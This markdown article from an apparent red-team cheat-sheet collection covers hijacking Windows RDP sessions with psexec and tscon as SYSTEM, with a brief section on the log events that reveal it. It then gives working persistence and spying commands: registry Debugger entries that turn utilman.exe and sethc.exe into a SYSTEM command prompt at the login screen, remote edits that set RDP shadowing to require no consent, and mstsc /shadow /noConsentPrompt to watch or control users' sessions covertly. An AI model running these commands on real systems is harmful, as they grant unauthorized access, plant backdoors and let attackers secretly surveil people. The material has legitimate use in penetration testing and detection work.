# RDP Session Hijacking & Stealthy RDP Persistence

**[← Back to Articles Catalog](../README.md)** · **[🦊 Fox Main Cheat Sheet](../../README.md)**

> [!NOTE]
> **Category:** `Red Team / Lateral Movement` · **Reading Time:** `~4 min`  
> **Topics:** `rdp-hijacking`, `tscon`, `lateral-movement`, `rdp-persistence`, `windows`  
>
> Hijacking active or disconnected Windows RDP sessions without knowing user plaintext passwords using `tscon.exe` as SYSTEM, paired with modern RDP persistence techniques.

---

## Overview

- [Part 1: RDP Session Hijacking Lab](#part-1-rdp-session-hijacking-lab)
- [Execution](#execution)
- [Observations](#observations)
- [References](#references)
- [RDP - Persistence](#rdp---persistence)
- [RDP Backdoor](#rdp-backdoor)
  - [utilman.exe](#utilmanexe)
  - [sethc.exe](#sethcexe)
- [RDP Shadowing](#rdp-shadowing)
- [References](#references-1)

---

## Part 1: RDP Session Hijacking Lab

## Execution

It is possible by design to switch from one user's desktop session to another through the Task Manager (one of the ways).

Below shows that there are two users on the system and currently the administrator session is in active:

![](../.assets/labs/rdp-admin.png)


![](../.assets/labs/rdp-login.png)

![](../.assets/labs/rdp-password.png)



Now this is where it gets interesting. It is possible to reconnect to a users session without knowing their password if you have `SYSTEM` level privileges on the system. \
Let's elevate to `SYSTEM` using psexec (privilege escalation exploits, service creation or any other technique will also do):

```
psexec -s cmd
```

![](../.assets/labs/rdp-system.png)

Enumerate available sessions on the host with `query user`:

![](../.assets/labs/rdp-sessions.png)


```csharp
cmd /k tscon 2 /dest:console
```

![](../.assets/labs/rdp-hijack-no-password.png)



## Observations

Looking at the logs, `tscon.exe` being executed as a `SYSTEM` user is something you may want to investigate further to make sure this is not a lateral movement attempt:

![](../.assets/labs/rdp-logs_1_.png)

Also, note how `event_data.LogonID` and event\_ids `4778` (logon) and `4779` (logoff) events can be used to figure out which desktop sessions got disconnected/reconnected:

![Administrator session disconnected](../.assets/labs/rdp-session-disconnect.png)


Just reinforcing the above - note the usernames and logon session IDs:

![](../.assets/labs/rdp-logon-sessions.png)

## References

<http://blog.gentilkiwi.com/securite/vol-de-session-rdp>

<http://www.korznikov.com/2017/03/0-day-or-feature-privilege-escalation.html>

<https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventID=4778>

<https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/tscon>

---

## RDP - Persistence

## RDP Backdoor

An RDP backdoor is a malicious technique where an attacker replaces the legitimate binary files of utility manager (utilman.exe) or sticky keys (sethc.exe) with a command prompt (cmd.exe) executable. This allows the attacker to gain unauthorized access to the system by launching a command prompt when the ease of access or sticky keys button is pressed on the login screen, bypassing the need for authentic credentials.

### utilman.exe

At the login screen, press Windows Key+U, and you get a cmd.exe window as SYSTEM.

```powershell
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /t REG_SZ /v Debugger /d "C:\windows\system32\cmd.exe" /f
```

### sethc.exe

Hit F5 a bunch of times when you are at the RDP login screen.

```powershell
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /t REG_SZ /v Debugger /d "C:\windows\system32\cmd.exe" /f
```

## RDP Shadowing

RDP shadowing is a feature of Remote Desktop Protocol (RDP) that allows a remote user to view or control another user's active RDP session on a Windows computer. This feature is typically used for remote assistance, training, or collaboration purposes, allowing one user to observe or take control of another user's desktop, applications, and input devices as if they were physically present at the computer.

**Requirements**

* `TermService` must be running

    ```ps1
    sc.exe \\MYSERVER query TermService
    sc.exe \\MYSERVER start TermService
    ```

* `SYSTEM` privilege or the account's password

**Enable RDP Shadowing**

Shadow Remote Desktop Session can be enabled by editing the `HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services` registry key.

| Value | Name                  | Description                                                                                                                                |
| ----- | --------------------- | ------------------------------------------------------------------------------------------------------------------------------------------ |
| 0     | Disable               | Remote control is disabled.                                                                                                                |
| 1     | EnableInputNotify     | The user of remote control has full control of the user's session, with the user's permission.                                             |
| 2     | EnableInputNoNotify   | The user of remote control has full control of the user's session; the user's permission is not required.                                  |
| 3     | EnableNoInputNotify   | The user of remote control can view the session remotely, with the user's permission; the remote user cannot actively control the session. |
| 4     | EnableNoInputNoNotify | The user of remote control can view the session remotely, but not actively control the session; the user's permission is not required.     |

Usually you want to be able to see and interact with the Remote Desktop: option 2 `EnableInputNoNotify`.

```ps1
reg.exe query "\\MYSERVER\HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services" /V Shadow
reg.exe add "\\MYSERVER\HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services" /V Shadow /T REG_DWORD /D 2 /F
```

If you encounter any trouble with the network, enable the `Remote Desktop - Shadow (TCP-In)` firewall rule.

```ps1
$so = New-CimSessionOption -Protocol Dcom
$s = New-CimSession -ComputerName MYSERVER -SessionOption $so
$fwrule = Get-CimInstance -Namespace ROOT\StandardCimv2 -ClassName MSFT_NetFirewallRule -Filter 'DisplayName="Remote Desktop - Shadow (TCP-In)"' -CimSession $s
$fwrule | Invoke-CimMethod -MethodName Enable
```

**Enumerate active users**

Query to enumerate active users on the machine.

```ps1
quser.exe /SERVER:MYSERVER
query.exe user /server:MYSERVER
qwinsta.exe /server:MYSERVER
```

**Use the shadow mode**

Use the `noConsentPrompt` parameter and specify the session ID obtained from the previous command.

```ps1
MSTSC [/v:<server[:port]>] /shadow:<sessionID> [/control] [/noConsentPrompt]
mstsc /v:SRV2016 /shadow:1 /noConsentPrompt
mstsc /v:SRV2016 /shadow:1 /noConsentPrompt /control
```

On older version you have to use  `tscon.exe` instead.

```ps1
psexec -s cmd
cmd /k tscon 2 /dest:console
```

## References

* [Spying on users using Remote Desktop Shadowing - Living off the Land - Mar 26, 2021 - @bitsadmin](https://blog.bitsadmin.com/spying-on-users-using-rdp-shadowing)
* [RDP Hijacking for Lateral Movement with tscon - ired.team - 2019](https://www.ired.team/offensive-security/lateral-movement/t1076-rdp-hijacking-for-lateral-movement)

---

**[`^        back to top        ^`](#overview)** · **[← Back to Articles Catalog](../README.md)**
